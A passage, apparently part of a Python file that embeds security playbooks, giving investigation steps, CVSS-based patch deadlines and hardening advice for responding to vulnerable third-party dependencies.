1. **Scan all dependencies** - mvn dependency-check:check
2. **Cross-reference with NVD** - verify CVE details
3. **Check exploitation status** - has vulnerability been exploited in wild
4. **Review application logs** - search for attack indicators
5. **Identify scope** - which features use vulnerable component

### Remediation Priority
- **CRITICAL (CVSS 9.0+)**: Patch within 24 hours
- **HIGH (CVSS 7.0-8.9)**: Patch within 7 days
- **MEDIUM (CVSS 4.0-6.9)**: Patch within 30 days
- **LOW (CVSS 0.1-3.9)**: Patch in next release cycle

### Post-Incident Hardening
1. Implement automated dependency scanning in CI/CD
2. Enable Renovate/Dependabot for automated PRs
3. Subscribe to security advisories for critical dependencies
4. Establish SLA for patching by severity
5. Create dependency update policy and process
```
'''

# Continue with remaining categories in next section...
# Categories 5-8: Data Integrity, Logging, API Abuse, Security Misconfiguration
# To be added in PART 3...

